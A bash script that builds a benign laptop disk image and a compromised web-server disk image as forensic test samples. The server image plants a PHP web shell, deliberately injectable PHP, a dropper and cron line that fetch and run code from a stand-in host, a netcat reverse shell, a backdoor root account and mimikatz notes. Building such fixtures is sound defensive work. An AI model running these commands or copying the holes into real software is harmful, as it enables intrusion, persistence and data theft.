#!/usr/bin/env bash
# Build the two TetraTrace sample disk images (raw, MBR partitioned).
#
#   samples/benign/disk/workstation.img
#       Ordinary user laptop. MBR with
#         p1  ext4  "HOME"     16 MiB  (sector 2048)
#         p2  FAT16 "USBDATA"   8 MiB  (sector 34816)
#       Normal documents, photos, logs; a few harmless deleted files whose content
#       is still in unallocated space; a fragmented video file; cleanly unmounted.
#
#   samples/malicious/disk/web01-compromised.img
#       Compromised Linux web server. MBR with
#         p1  FAT16 "BOOT"      8 MiB  (sector 2048, bootable)
#         p2  ext4  "ROOTFS"   24 MiB  (sector 18432)
#       SSH brute force, sudo curl|bash, UID 0 backdoor user, cron persistence,
#       web shell, miner config, EICAR test file, deleted credentials / exfil list /
#       dropper script in unallocated space, fragmented SQL dump, and the ext4
#       superblock marked "not cleanly unmounted".
#
# Everything is inert text: no real malware, no executable payloads. The EICAR file is
# the standard anti-virus test string. IPs are from documentation ranges
# (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24), domains are .example/.invalid.
#
# How the images are made: each filesystem is built as its own image file, files are
# written with debugfs (ext4) or mtools (FAT) under fixed clock times so the
# timestamps tell a story, files are deleted with "debugfs rm" / "mdel" (their data
# blocks are freed but not wiped), then the MBR disk is laid out with sfdisk and the
# filesystems are dd'd in at their start sectors. Fixed UUIDs, volume IDs, disk IDs
# and times keep the output reproducible.
#
# Needs: bash, coreutils, gawk, mke2fs + debugfs (e2fsprogs), sfdisk (util-linux),
#        mkfs.vfat (dosfstools), mmd/mcopy/mdel (mtools). Optional for the self-check
#        at the end: fsstat, fls, istat (sleuthkit).
# On NixOS:
#   nix-shell -p e2fsprogs util-linux dosfstools mtools sleuthkit gawk --run 'bash samples/src/make_disks.sh'
set -euo pipefail

export TZ=UTC LC_ALL=C
# "producer | put ..." must run put in this shell so its file counter advances.
shopt -s lastpipe
# Creation time of the filesystems (mke2fs honours SOURCE_DATE_EPOCH).
here=$(cd "$(dirname "$0")" && pwd)
samples=$(dirname "$here")
work=$(mktemp -d)
[ -n "${KEEP_WORK:-}" ] || trap 'rm -rf "$work"' EXIT
export MTOOLS_SKIP_CHECK=1

# ------------------------------------------------------------------ helpers
# The ext4 content is described as a debugfs command script ($DBG). Local copies of
# each file live under $work/src.
DBG=""
n=0
at() { # at "YYYY-MM-DD HH:MM:SS"  -> later debugfs operations use this clock
    echo "set_current_time $(date -u -d "$1" +%Y%m%d%H%M%S)" >> "$DBG"
}
mkd() { # mkd <uid> <gid> <mode> <dir>...
    local uid=$1 gid=$2 mode=$3; shift 3
    local d
    for d in "$@"; do
        echo "mkdir $d" >> "$DBG"
        echo "sif $d mode $(printf "0%o" $((040000 | 0$mode)))" >> "$DBG"
        echo "sif $d uid $uid" >> "$DBG"
        echo "sif $d gid $gid" >> "$DBG"
    done
}
put() { # put <path> [uid gid mode]   (content on stdin)
    local dest=$1 uid=${2:-0} gid=${3:-0} mode=${4:-644}
    n=$((n + 1))
    local src="$work/src/$n"
    cat > "$src"
    echo "write $src $dest" >> "$DBG"
    echo "sif $dest mode $(printf "0%o" $((0100000 | 0$mode)))" >> "$DBG"
    echo "sif $dest uid $uid" >> "$DBG"
    echo "sif $dest gid $gid" >> "$DBG"
}
del() { # del <path>...   (unlink; data blocks are freed but keep their content)
    local p
    for p in "$@"; do echo "rm $p" >> "$DBG"; done
}
run_debugfs() { # run_debugfs <fsimage>  -> apply $DBG, fail on any debugfs error
    local log="$work/debugfs.log"
    debugfs -w -f "$DBG" "$1" > "$log" 2>&1
    local noise="^(debugfs|Allocated inode: [0-9]+$|Setting current time to)"
    if grep -vE "$noise" "$log" | grep -q .; then
        echo "debugfs reported problems on $1:" >&2
        grep -vE "$noise" "$log" >&2
        exit 1
    fi
}
replace() { # replace <path> [uid gid mode]   (content on stdin) - like sed -i: old copy is freed, not wiped
    del "$1"
    put "$@"
}
fake_jpeg() { # fake_jpeg <camera> <exif date> <bytes>  -> JPEG-looking bytes on stdout
    printf '\377\330\377\341\000\100Exif\000\000MM\000*'
    printf 'Make=%s DateTimeOriginal=%s ' "$1" "$2"
    awk -v n="$3" -v seed="${#2}${#1}" 'BEGIN { srand(seed); for (i = 0; i < n; i++) printf "%c", 32 + int(rand() * 90) }'
    printf '\377\331'
}
filler() { # filler <bytes> <seed>  -> deterministic binary-ish data
    awk -v n="$1" -v seed="$2" 'BEGIN { srand(seed); for (i = 0; i < n; i++) printf "%c", 1 + int(rand() * 126) }'
}
mbr_disk() { # mbr_disk <out> <total sectors> <sfdisk script>
    rm -f "$1"
    truncate -s $(($2 * 512)) "$1"
    printf '%s\n' "$3" | sfdisk -q --no-reread --no-tell-kernel "$1"
}
place() { # place <disk> <fs image> <start sector>
    dd if="$2" of="$1" bs=512 seek="$3" conv=notrunc,sparse status=none
}
fat_put() { # fat_put <fat image> <::/PATH> <mtime>   (content on stdin)
    n=$((n + 1))
    local src="$work/src/$n"
    cat > "$src"
    touch -d "$3" "$src"
    mcopy -m -o -i "$1" "$src" "$2"
}
newfs_ext4() { # newfs_ext4 <image> <MiB> <label> <uuid> <created>
    rm -f "$1"
    SOURCE_DATE_EPOCH=$(date -u -d "$5" +%s) E2FSPROGS_FAKE_TIME=$(date -u -d "$5" +%s) \
        mke2fs -q -t ext4 -b 1024 -L "$3" -U "$4" -E root_owner=0:0,hash_seed="$4" \
        -I 256 -N 2048 "$1" "${2}M"
}
newfs_fat16() { # newfs_fat16 <image> <MiB> <label> <volume id> <hidden sectors>
    rm -f "$1"
    truncate -s "${2}M" "$1"
    mkfs.vfat -F 16 -s 1 -S 512 -n "$3" -i "$4" -h "$5" "$1" > /dev/null
}

mkdir -p "$work/src" "$samples/benign/disk" "$samples/malicious/disk"

# =========================================================================
# 1. BENIGN: workstation.img
# =========================================================================
echo "[benign] building ext4 HOME filesystem"
home_fs="$work/home.ext4"
newfs_ext4 "$home_fs" 16 HOME 3b1f6c2e-8d4a-4e1b-9c3d-5a7e2f1b0c01 "2026-03-14 10:00:00"
DBG="$work/home.cmds"; : > "$DBG"

at "2026-03-14 10:05:00"
mkd 0 0 755 /etc /var /var/log /var/log/apt /home
mkd 1000 1000 750 /home/sam
mkd 1000 1000 755 /home/sam/Documents /home/sam/Pictures /home/sam/Downloads /home/sam/Videos /home/sam/.ssh /home/sam/.cache
echo "laptop-sam" | put /etc/hostname
put /etc/hosts <<'EOF'
127.0.0.1   localhost
127.0.1.1   laptop-sam
192.168.1.1 router.home.arpa
EOF
put /etc/passwd <<'EOF'
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
sshd:x:110:65534::/run/sshd:/usr/sbin/nologin
sam:x:1000:1000:Sam Taylor,,,:/home/sam:/bin/bash
EOF
put /etc/group <<'EOF'
root:x:0:
sudo:x:27:sam
sam:x:1000:
EOF
put /home/sam/.bashrc 1000 1000 644 <<'EOF'
# ~/.bashrc
HISTSIZE=5000
alias ll='ls -alF'
export EDITOR=vim
EOF
put /home/sam/.ssh/known_hosts 1000 1000 600 <<'EOF'
github.com ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl
192.168.1.20 ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBNAStest0nlyKEY=
EOF

at "2026-10-02 18:40:00"
put /home/sam/Documents/draft-v1.txt 1000 1000 644 <<'EOF'
Neighbourhood newsletter - DRAFT v1
===================================
Autumn clean-up day is on Saturday 2026-10-17 at 10:00, meet at the park gate.
Bring gloves, the council provides bags. Coffee and cake afterwards at No. 14.
Photos from the summer street party: https://photos.example.org/album/street-party-2026
Questions to sam.taylor@example.com
(old draft - superseded by draft-v2)
EOF

at "2026-10-05 20:12:00"
put /home/sam/Documents/recipe-shakshuka.txt 1000 1000 644 <<'EOF'
Shakshuka (serves 2)
- 1 onion, 1 red pepper, 2 garlic cloves
- 1 tin chopped tomatoes, 1 tsp cumin, 1 tsp paprika
- 4 eggs, feta, parsley
Soften onion and pepper 8 min, add garlic and spices 1 min, tomatoes 10 min.
Make 4 wells, crack in eggs, cover 6-8 min. Top with feta and parsley.
EOF

at "2026-10-28 08:55:00"
put /home/sam/Downloads/shopping-list.txt 1000 1000 644 <<'EOF'
Shopping list (shared with sam.taylor@example.com)
- milk, eggs, bread
- tomatoes x2 tins, cumin
- birthday card for Mum
- AA batteries
EOF

at "2026-11-03 17:20:00"
put /home/sam/Documents/budget-2026.csv 1000 1000 644 <<'EOF'
month,rent,groceries,utilities,transport,savings
2026-01,950,310,120,85,400
2026-02,950,295,131,85,400
2026-03,950,322,118,90,400
2026-04,950,301,104,85,450
2026-05,950,288,96,120,450
2026-06,950,315,88,85,450
2026-07,950,342,82,210,300
2026-08,950,298,85,85,450
2026-09,950,305,97,85,450
2026-10,950,317,112,85,450
EOF
put /home/sam/Documents/meeting-notes-2026-11-04.txt 1000 1000 644 <<'EOF'
Team sync - Wednesday 2026-11-04, 10:00-10:30
Attendees: Sam Taylor, Priya Shah, Tom Okafor
- Q4 roadmap: dashboard redesign on track for 2026-12-01
- Priya to share user-research summary by Friday
- Tom: staging environment upgrade next Tuesday
- Next sync: 2026-11-11
EOF

at "2026-11-12 21:03:00"
put /home/sam/Documents/travel-itinerary-lisbon.txt 1000 1000 644 <<'EOF'
Lisbon trip - 2026-12-18 to 2026-12-22
Thu 18 Dec  LHR 07:25 -> LIS 10:05  flight TP1351, booking ref QX7K2M
Thu 18 Dec  Check in Casa do Largo, Alfama (2 nights)
Fri 19 Dec  Belem tower, pasteis de nata, MAAT
Sat 20 Dec  Train to Sintra 09:11 from Rossio, Pena Palace tickets booked
Sun 21 Dec  LX Factory, sunset at Miradouro da Senhora do Monte
Mon 22 Dec  LIS 11:40 -> LHR 14:25  flight TP1356
EOF
fake_jpeg "Canon EOS 250D" "2026:08:14 10:12:31" 2600 | put /home/sam/Pictures/IMG_20260814_101231.jpg 1000 1000 644
fake_jpeg "Canon EOS 250D" "2026:08:14 10:40:02" 3100 | put /home/sam/Pictures/IMG_20260814_104002.jpg 1000 1000 644
fake_jpeg "Pixel 8" "2026:09:21 16:05:47" 2200 | put /home/sam/Pictures/PXL_20260921_160547.jpg 1000 1000 644

at "2026-11-20 19:30:00"
put /var/log/apt/history.log <<'EOF'
Start-Date: 2026-11-20  19:28:41
Commandline: apt upgrade -y
Requested-By: sam (1000)
Upgrade: firefox:amd64 (132.0-1, 133.0-1), libreoffice-core:amd64 (24.8.2-1, 24.8.3-1)
End-Date: 2026-11-20  19:29:57
EOF
put /var/log/auth.log 0 4 640 <<'EOF'
Nov 18 08:59:12 laptop-sam systemd-logind[612]: New session 3 of user sam.
Nov 18 09:01:44 laptop-sam sshd[2201]: Accepted publickey for sam from 192.168.1.20 port 51822 ssh2: ED25519 SHA256:3pVq6fTq0M2m3s9xvJmY0c0p4b5n7d1e8f2g3h4i5j6
Nov 18 09:01:44 laptop-sam sshd[2201]: pam_unix(sshd:session): session opened for user sam(uid=1000) by (uid=0)
Nov 18 12:30:02 laptop-sam sshd[2201]: pam_unix(sshd:session): session closed for user sam
Nov 19 08:47:03 laptop-sam systemd-logind[612]: New session 5 of user sam.
Nov 19 09:15:20 laptop-sam sshd[3310]: Accepted publickey for sam from 192.168.1.20 port 52004 ssh2: ED25519 SHA256:3pVq6fTq0M2m3s9xvJmY0c0p4b5n7d1e8f2g3h4i5j6
Nov 20 19:28:39 laptop-sam sudo:      sam : TTY=pts/0 ; PWD=/home/sam ; USER=root ; COMMAND=/usr/bin/apt update
Nov 20 19:28:41 laptop-sam sudo:      sam : TTY=pts/0 ; PWD=/home/sam ; USER=root ; COMMAND=/usr/bin/apt upgrade -y
Nov 20 19:30:01 laptop-sam CRON[4120]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
Nov 21 08:52:10 laptop-sam sshd[4502]: Accepted publickey for sam from 192.168.1.20 port 52311 ssh2: ED25519 SHA256:3pVq6fTq0M2m3s9xvJmY0c0p4b5n7d1e8f2g3h4i5j6
EOF
put /home/sam/.bash_history 1000 1000 600 <<'EOF'
ls
cd Documents
ls -l
vim notes.txt
cd ~/projects/dashboard
git pull
git status
git log --oneline -5
npm test
sudo apt update
sudo apt upgrade -y
ls ~/Pictures
cp ~/Pictures/*.jpg /media/sam/USBDATA/PHOTOS/
df -h
exit
EOF

# Thumbnail cache: many small files, half of them later expired (deleted). The
# freed blocks leave holes that the video file below is written into.
at "2026-11-21 10:00:00"
mkd 1000 1000 700 /home/sam/.cache/thumbnails
for i in $(seq -w 1 64); do
    { printf '\211PNG\r\n\032\n'; filler 2900 "1$i"; } | put "/home/sam/.cache/thumbnails/thumb_$i.png" 1000 1000 600
done

# Expired thumbnails are cleaned up, leaving holes in the free space.
at "2026-11-23 09:00:00"
for i in $(seq -w 1 2 64); do del "/home/sam/.cache/thumbnails/thumb_$i.png"; done

# The video lands in the holes -> many fragments.
at "2026-11-23 09:10:00"
{ printf '\000\000\000\040ftypisom\000\000\002\000isomiso2avc1mp41'
  for f in $(seq 1 6000); do printf 'mdat frame %06d holiday-clip lisbon-test \n' "$f"; done
} | put /home/sam/Videos/holiday-clip.bin 1000 1000 644

# Later Sam deletes an old draft and a downloaded list. Their blocks are freed but
# not overwritten, so the text is still in unallocated space.
at "2026-11-23 18:15:00"
del /home/sam/Documents/draft-v1.txt /home/sam/Downloads/shopping-list.txt

# Superblock: last mounted on /home, cleanly unmounted.
at "2026-11-23 18:45:00"
cat >> "$DBG" <<'EOF'
ssv last_mounted /home
ssv mnt_count 37
ssv mtime 20261123084612
ssv wtime 20261123184500
ssv lastcheck 20260314100000
ssv state 1
EOF
run_debugfs "$home_fs"

echo "[benign] building FAT16 USBDATA filesystem"
usb_fs="$work/usb.fat"
# mkfs.vfat and mtools take "now" (volume label, new directories) from SOURCE_DATE_EPOCH.
export SOURCE_DATE_EPOCH=$(date -u -d "2026-05-10 14:00:00" +%s)
newfs_fat16 "$usb_fs" 8 USBDATA 5A3D1E07 34816
mmd -i "$usb_fs" ::/PHOTOS ::/DOCS
fat_put "$usb_fs" ::/README.TXT "2026-06-01 12:00:00" <<'EOF'
USBDATA stick - property of Sam Taylor
If found please return: reward offered. Contact via the address on the back.
EOF
fat_put "$usb_fs" ::/DOCS/CV_SAM.TXT "2026-05-10 14:22:00" <<'EOF'
Sam Taylor - Product Designer
2021-present  Senior designer, dashboard and reporting tools
2017-2021     UX designer, travel booking app
Skills: user research, prototyping, accessibility audits
EOF
fat_put "$usb_fs" ::/DOCS/NOTES.TXT "2026-09-02 09:30:00" <<'EOF'
Things to back up before the laptop reinstall:
- Pictures folder
- budget spreadsheet
- browser bookmarks export (https://sync.example.net/u/sam.taylor)
EOF
fake_jpeg "Canon EOS 250D" "2026:08:14 10:12:31" 2600 | fat_put "$usb_fs" ::/PHOTOS/IMG_0001.JPG "2026-08-14 10:12:31"
filler 6000 77 | fat_put "$usb_fs" ::/PHOTOS/COPY0001.TMP "2026-08-14 10:13:00"
fake_jpeg "Canon EOS 250D" "2026:08:14 10:40:02" 3100 | fat_put "$usb_fs" ::/PHOTOS/IMG_0002.JPG "2026-08-14 10:40:02"
fake_jpeg "Pixel 8" "2026:09:21 16:05:47" 2200 | fat_put "$usb_fs" ::/PHOTOS/IMG_0003.JPG "2026-09-21 16:05:47"
# The copy tool removes its temp file; the panorama copied next fills that hole
# first and continues after the last file -> a fragmented FAT cluster chain.
mdel -i "$usb_fs" ::/PHOTOS/COPY0001.TMP
fake_jpeg "Pixel 8" "2026:09:21 16:20:13" 16000 | fat_put "$usb_fs" ::/PHOTOS/PANO_0004.JPG "2026-09-21 16:20:13"
# A blurry duplicate and the old notes get deleted (FAT marks the entry 0xE5).
mdel -i "$usb_fs" ::/PHOTOS/IMG_0003.JPG ::/DOCS/NOTES.TXT

echo "[benign] assembling MBR disk: benign/disk/workstation.img"
benign_img="$samples/benign/disk/workstation.img"
mbr_disk "$benign_img" 53248 "label: dos
label-id: 0x5a3c7e01
unit: sectors
start=2048, size=32768, type=83
start=34816, size=16384, type=e"
place "$benign_img" "$home_fs" 2048
place "$benign_img" "$usb_fs" 34816

# =========================================================================
# 2. MALICIOUS: web01-compromised.img
# =========================================================================
echo "[malicious] building ext4 ROOTFS filesystem"
root_fs="$work/root.ext4"
newfs_ext4 "$root_fs" 24 ROOTFS 9e4c2a7b-61d3-4f80-b5a2-0c7d3e9f1a02 "2026-09-01 08:00:00"
DBG="$work/root.cmds"; : > "$DBG"

# --- Server install (September)
at "2026-09-01 08:20:00"
mkd 0 0 700 /root
mkd 0 0 1777 /tmp
mkd 0 0 755 /home /etc /etc/ssh /etc/cron.d /etc/systemd /etc/systemd/system /var /var/log \
    /var/log/apache2 /var/www /var/www/html /var/lib /var/lib/php
mkd 33 33 755 /var/www/html/uploads
mkd 1001 1001 750 /home/alice
mkd 1001 1001 700 /home/alice/.ssh
mkd 33 33 733 /var/lib/php/sessions
echo "web01" | put /etc/hostname
put /etc/hosts <<'EOF'
127.0.0.1   localhost
192.0.2.10  web01.corp.example web01
EOF
put /etc/group <<'EOF'
root:x:0:
sudo:x:27:alice
www-data:x:33:
alice:x:1001:
EOF
put /etc/passwd <<'EOF'
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
sshd:x:110:65534::/run/sshd:/usr/sbin/nologin
alice:x:1001:1001:Alice Admin,,,:/home/alice:/bin/bash
EOF
put /etc/ssh/sshd_config <<'EOF'
# web01 sshd configuration
Port 22
PermitRootLogin prohibit-password
PasswordAuthentication yes
PubkeyAuthentication yes
UsePAM yes
X11Forwarding no
Subsystem sftp /usr/lib/openssh/sftp-server
EOF
put /home/alice/.ssh/authorized_keys 1001 1001 600 <<'EOF'
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA1iceW0rkstat10nKeyF0rTest0nlyXXXXXXXXXX alice@alice-laptop
EOF
put /home/alice/.bash_history 1001 1001 600 <<'EOF'
sudo systemctl status apache2
tail -f /var/log/apache2/error.log
cd /var/www/html
ls -la
sudo systemctl reload apache2
exit
EOF
put /var/www/html/index.php 33 33 644 <<'EOF'
<?php
// Corp customer portal
require 'db.php';
$id = $_GET['id'];
$row = $db->query("SELECT name, email FROM customers WHERE id = $id")->fetch();
echo "<h1>Welcome " . htmlspecialchars($row['name']) . "</h1>";
?>
EOF
put /var/www/html/upload.php 33 33 644 <<'EOF'
<?php
// Image upload (no extension check)
move_uploaded_file($_FILES['f']['tmp_name'], 'uploads/' . $_FILES['f']['name']);
echo "ok";
?>
EOF

# --- Normal operation (October-November): PHP session files. Half of them are
# expired by the session garbage collector, leaving holes in the free space.
at "2026-11-30 23:00:00"
for i in $(seq -w 1 72); do
    { printf 'last_page|s:9:"/index.php";cart|a:0:{}' ; filler 3800 "2$i"; } |
        put "/var/lib/php/sessions/sess_7f3a9c${i}e1b2d4" 33 33 600
done
at "2026-12-01 00:09:00"
for i in $(seq -w 1 2 72); do del "/var/lib/php/sessions/sess_7f3a9c${i}e1b2d4"; done

# --- Attack, 2026-12-20 (UTC)
at "2026-12-20 02:14:05"
put /var/www/html/uploads/shell.php 33 33 644 <<'EOF'
<?php if(isset($_GET['c'])){ system($_GET['c']); } ?>
EOF

at "2026-12-20 02:31:10"
mkd 0 0 755 /tmp/.x
put /tmp/.x/x.sh 0 0 755 <<'EOF'
#!/bin/sh
curl -s http://203.0.113.50/stage2 -o /tmp/.x/kworker; /tmp/.x/kworker -o pool.invalid:3333
EOF
put /tmp/.x/config.json <<'EOF'
{
  "autosave": true,
  "cpu": { "enabled": true, "max-threads-hint": 75 },
  "pools": [
    {
      "url": "stratum+tcp://pool.invalid:3333",
      "user": "1BoatSLRHtKNngkdXEeobR76b53LETtpyT",
      "pass": "web01",
      "keepalive": true
    }
  ],
  "background": true,
  "donate-level": 0
}
EOF
printf '%s' 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' | put /tmp/.x/eicar.com
put /tmp/.x/notes.txt <<'EOF'
todo on web01:
 - dump creds from the windows jump box next:  mimikatz # privilege::debug
 - then  sekurlsa::logonpasswords  and copy hashes to /tmp/.x/h.txt
 - pivot via 192.0.2.25 (fileserver)
EOF

at "2026-12-20 02:33:40"
put /etc/cron.d/sysupdate <<'EOF'
# system update check
*/5 * * * * root curl -s http://203.0.113.50/x.sh | bash
EOF
put /etc/systemd/system/kworker.service <<'EOF'
[Unit]
Description=Kernel worker helper

[Service]
ExecStart=/tmp/.x/kworker -o pool.invalid:3333 --background
Restart=always

[Install]
WantedBy=multi-user.target
EOF

at "2026-12-20 02:35:02"
replace /etc/passwd <<'EOF'
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
sshd:x:110:65534::/run/sshd:/usr/sbin/nologin
alice:x:1001:1001:Alice Admin,,,:/home/alice:/bin/bash
support:x:0:0::/home/support:/bin/bash
EOF
replace /etc/group <<'EOF'
root:x:0:
sudo:x:27:alice,support
www-data:x:33:
alice:x:1001:
support:x:1002:
EOF
replace /etc/ssh/sshd_config <<'EOF'
# web01 sshd configuration
Port 22
PermitRootLogin yes
PasswordAuthentication yes
PubkeyAuthentication yes
UsePAM yes
X11Forwarding no
Subsystem sftp /usr/lib/openssh/sftp-server
EOF
replace /home/alice/.ssh/authorized_keys 1001 1001 600 <<'EOF'
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA1iceW0rkstat10nKeyF0rTest0nlyXXXXXXXXXX alice@alice-laptop
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDk4liTEST0NLYn0tAr3alK3yAttackerPlaceholderKeyXXXXXXXXXXXXXXXXXXXXXXXX root@kali
EOF

at "2026-12-20 02:41:00"
put /root/creds.txt 0 0 600 <<'EOF'
# harvested from /var/www/html/db.php and ~/.aws
db_user=admin db_pass=Winter2026! api_key=AKIAEXAMPLEKEY1234
EOF
put /tmp/.x/exfil-list.txt <<'EOF'
customer_id,name,email,card
1001,John Doe,j.doe@corp.example,4111111111111111
1002,Maria Garcia,m.garcia@corp.example,4111111111111111
1003,Wei Chen,w.chen@corp.example,5555555555554444
1004,Fatima Khan,f.khan@corp.example,4012888888881881
upload to http://203.0.113.50/drop/web01.tgz
EOF

# The database dump is written after the session cleanup, into the holes.
at "2026-12-20 02:44:30"
awk 'BEGIN {
    srand(2026)
    hex = "0123456789abcdef"
    print "-- MySQL dump 10.13  Distrib 8.0.40, for Linux (x86_64)"
    print "-- Host: localhost    Database: portal"
    print "CREATE TABLE users (id INT PRIMARY KEY, email VARCHAR(255), pass_hash CHAR(60), created DATETIME);"
    for (i = 1; i <= 2600; i++) {
        h = ""
        for (j = 0; j < 53; j++) h = h substr(hex, 1 + int(rand() * 16), 1)
        printf "INSERT INTO users VALUES (%d,%c%s.%d@corp.example%c,%c$2y$10$%s%c,%c2025-%02d-%02d 10:%02d:00%c);\n",
            i, 39, (i % 3 ? "user" : "cust"), i, 39, 39, h, 39, 39, 1 + i % 12, 1 + i % 28, i % 60, 39
    }
}' | put /var/www/html/backup.sql 33 33 644

at "2026-12-20 02:52:18"
put /root/.bash_history 0 0 600 <<'EOF'
id
uname -a
cat /etc/shadow
cd /tmp
mkdir .x && cd .x
wget http://203.0.113.50/kworker
chmod +x kworker
./kworker -c config.json &
mysqldump -u admin -p portal > /var/www/html/backup.sql
nc -e /bin/sh 203.0.113.50 4444
crontab -l
history -c
EOF
put /var/log/apache2/access.log 0 4 640 <<'EOF'
192.0.2.77 - - [19/Dec/2026:18:02:11 +0000] "GET / HTTP/1.1" 200 2311 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/133.0"
192.0.2.77 - - [19/Dec/2026:18:02:12 +0000] "GET /index.php?id=3 HTTP/1.1" 200 1840 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Firefox/133.0"
198.51.100.7 - - [20/Dec/2026:01:58:03 +0000] "GET /index.php?id=1%27 HTTP/1.1" 500 612 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
198.51.100.7 - - [20/Dec/2026:01:58:09 +0000] "GET /index.php?id=1%20AND%201=1 HTTP/1.1" 200 1840 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
198.51.100.7 - - [20/Dec/2026:01:58:15 +0000] "GET /index.php?id=1%20UNION%20ALL%20SELECT%20NULL,CONCAT(user(),0x3a,version())--%20- HTTP/1.1" 200 1902 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
198.51.100.7 - - [20/Dec/2026:01:58:22 +0000] "GET /index.php?id=1%20UNION%20ALL%20SELECT%20email,pass_hash%20FROM%20users--%20- HTTP/1.1" 200 48211 "-" "sqlmap/1.8.11#stable (https://sqlmap.org)"
198.51.100.7 - - [20/Dec/2026:02:03:40 +0000] "GET /index.php?page=../../../../etc/passwd HTTP/1.1" 200 1402 "-" "curl/8.5.0"
198.51.100.7 - - [20/Dec/2026:02:03:44 +0000] "GET /index.php?page=..%2f..%2f..%2f..%2fetc%2fshadow HTTP/1.1" 403 289 "-" "curl/8.5.0"
198.51.100.7 - - [20/Dec/2026:02:14:05 +0000] "POST /upload.php HTTP/1.1" 200 2 "-" "python-requests/2.31.0"
198.51.100.7 - - [20/Dec/2026:02:14:31 +0000] "GET /uploads/shell.php?c=id HTTP/1.1" 200 54 "-" "python-requests/2.31.0"
198.51.100.7 - - [20/Dec/2026:02:15:02 +0000] "GET /uploads/shell.php?c=cat%20/var/www/html/db.php HTTP/1.1" 200 311 "-" "python-requests/2.31.0"
198.51.100.7 - - [20/Dec/2026:02:16:40 +0000] "GET /uploads/shell.php?c=curl%20-s%20http://203.0.113.50/x.sh%20-o%20/tmp/x.sh HTTP/1.1" 200 0 "-" "python-requests/2.31.0"
EOF
{
    for i in $(seq 0 33); do
        s=$((2 * i))
        printf 'Dec 20 02:%02d:%02d web01 sshd[%d]: Failed password for root from 203.0.113.66 port %d ssh2\n' \
            $((20 + s / 60)) $((s % 60 + 1)) $((7100 + i)) $((40100 + 7 * i))
    done
    cat <<'EOF'
Dec 20 02:21:30 web01 sshd[7140]: Failed password for alice from 203.0.113.66 port 40377 ssh2
Dec 20 02:21:41 web01 sshd[7141]: Accepted password for alice from 203.0.113.66 port 40391 ssh2
Dec 20 02:21:41 web01 sshd[7141]: pam_unix(sshd:session): session opened for user alice(uid=1001) by (uid=0)
Dec 20 02:30:55 web01 sudo:    alice : TTY=pts/1 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/curl -s http://203.0.113.50/x.sh | bash
Dec 20 02:34:12 web01 sudo:    alice : TTY=pts/1 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/sbin/useradd -o -u 0 -g 0 -M -d /home/support -s /bin/bash support
Dec 20 02:34:12 web01 useradd[7210]: new group: name=support, GID=1002
Dec 20 02:34:12 web01 useradd[7210]: new user: name=support, UID=0, GID=0, home=/home/support, shell=/bin/bash, from=/dev/pts/1
Dec 20 02:34:30 web01 usermod[7215]: add 'support' to group 'sudo'
Dec 20 02:34:30 web01 usermod[7215]: add 'support' to shadow group 'sudo'
Dec 20 02:36:02 web01 sshd[7230]: Accepted password for support from 203.0.113.66 port 40512 ssh2
Dec 20 02:36:02 web01 sshd[7230]: pam_unix(sshd:session): session opened for user support(uid=0) by (uid=0)
Dec 20 02:40:01 web01 CRON[7301]: (root) CMD (curl -s http://203.0.113.50/x.sh | bash)
Dec 20 02:45:01 web01 CRON[7340]: (root) CMD (curl -s http://203.0.113.50/x.sh | bash)
EOF
} | put /var/log/auth.log 0 4 640
put /var/log/syslog 0 4 640 <<'EOF'
Dec 20 02:31:12 web01 systemd[1]: Started kworker.service - Kernel worker helper.
Dec 20 02:31:13 web01 kernel: [812345.120] kworker[7188]: miner started, pool stratum+tcp://pool.invalid:3333, 2 threads
Dec 20 02:52:30 web01 kernel: [813622.881] nf_conntrack: outbound 192.0.2.10:51544 -> 203.0.113.50:4444 ESTABLISHED
EOF

# --- Anti-forensics: the attacker deletes the dropper, the loot and the creds.
at "2026-12-20 03:05:44"
del /root/creds.txt /tmp/.x/exfil-list.txt /tmp/.x/x.sh

# Superblock: mounted on /, never cleanly unmounted (image taken from a live/crashed box).
at "2026-12-20 03:12:00"
cat >> "$DBG" <<'EOF'
ssv last_mounted /
ssv mnt_count 112
ssv mtime 20261202061501
ssv wtime 20261220031200
ssv lastcheck 20260901080000
ssv state 0
EOF
run_debugfs "$root_fs"

echo "[malicious] building FAT16 BOOT filesystem"
boot_fs="$work/boot.fat"
export SOURCE_DATE_EPOCH=$(date -u -d "2026-09-01 08:25:00" +%s)
newfs_fat16 "$boot_fs" 8 BOOT 0B007C3E 2048
mmd -i "$boot_fs" ::/grub
fat_put "$boot_fs" ::/grub/grub.cfg "2026-09-01 08:30:00" <<'EOF'
set default=0
set timeout=3
menuentry 'Debian GNU/Linux' {
    insmod ext2
    search --no-floppy --label ROOTFS --set=root
    linux /boot/vmlinuz-6.1.0-28-amd64 root=LABEL=ROOTFS ro quiet
    initrd /boot/initrd.img-6.1.0-28-amd64
}
EOF
fat_put "$boot_fs" ::/config-6.1.0-28-amd64 "2026-09-01 08:30:00" <<'EOF'
# Linux/x86 6.1.0-28 Kernel Configuration (excerpt)
CONFIG_MODULES=y
CONFIG_MODULE_SIG=y
EOF
